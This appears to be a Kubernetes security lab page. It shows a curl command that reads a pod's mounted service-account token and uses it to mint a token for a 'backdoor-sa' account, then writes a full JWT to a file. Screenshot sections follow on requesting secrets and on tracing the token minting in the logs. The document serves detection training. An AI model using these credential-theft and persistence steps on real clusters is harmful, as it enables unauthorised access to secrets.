---
title: "Kubernetes: Minting Tokens"
weight: 8
---

# Mint Token

TOKEN=\$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)  
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt  
-H "Authorization: Bearer \$TOKEN"  
-H "Content-Type: application/json"  
-X POST  
[*https://kubernetes.default.svc/api/v1/namespaces/default/serviceaccounts/backdoor-sa/token  
*](https://kubernetes.default.svc/api/v1/namespaces/default/serviceaccounts/backdoor-sa/token) -d '{  
"kind": "TokenRequest",  
"apiVersion": "authentication.k8s.io/v1",  
"spec": {  
"expirationSeconds": 3600  
}  
}'

# Echo to File

echo "eyJhbGciOiJSUzI1NiIsImtpZCI6InEwaVZyeUxjS25zcVlLRXZ5Y0NlMUFvZjdLcUV4VXpQWEk2Vk1ac085Y0kifQ.eyJhdWQiOlsiaHR0cHM6Ly9rdWJlcm5ldGVzLmRlZmF1bHQuc3ZjLmNsdXN0ZXIubG9jYWwiXSwiZXhwIjoxNzk1ODI5NDY1LCJpYXQiOjE3OTU4MjU4NjUsImlzcyI6Imh0dHBzOi8va3ViZXJuZXRlcy5kZWZhdWx0LnN2Yy5jbHVzdGVyLmxvY2FsIiwianRpIjoiZGZmNDFmOWUtOWFlMC00MTA1LWFiODQtNTNiMmU4YzU1NmI1Iiwia3ViZXJuZXRlcy5pbyI6eyJuYW1lc3BhY2UiOiJkZWZhdWx0Iiwic2VydmljZWFjY291bnQiOnsibmFtZSI6ImJhY2tkb29yLXNhIiwidWlkIjoiOWYwZmIwNjQtMDAyNS00ZWFhLTg0OTktZDIyOTY2ZGI4MjFmIn19LCJuYmYiOjE3OTU4MjU4NjUsInN1YiI6InN5c3RlbTpzZXJ2aWNlYWNjb3VudDpkZWZhdWx0OmJhY2tkb29yLXNhIn0.NaBo95DX7U2_bXbmqWnb74v1b4guN-lbp4KEbf7wb3FUT6WdIQuZd7PyIl8r9eGWDsmgM1gvi3YjmhfLjMl1Pm4snmjSsmBQg05elVFmVrOwLQy_SOi_Id_Tb4U6Qnd2hz-8zzGgtnTvuU0MxfVm1BV7_NlSUHMb0vgXa_Oh7ZoaJckbTHoYW9N1LwiBx0BeAVuIfiyAgTjWjLv8mwZo2YSbtsp1Q4opiO1cK2jiSMMOwa2jIwe_IOwFmof4Pjd7F_F9Tc61DkNGn4tioMzJ-rvTbBXApSf-5u983TCqnEcKljc27PJoJncuEgETTFt086yFfzdd4dxL0kGe2K7F0w" \> token.txt

# Validate File and Variable

![screenshot](images/image3.png)

# Request Secrets

![screenshot](images/image2.png)

# Validate through the logs who minted the token after finding anomalous secrets request

![screenshot](images/image1.png)

# Identify Secrets Request

![screenshot](images/image4.png)
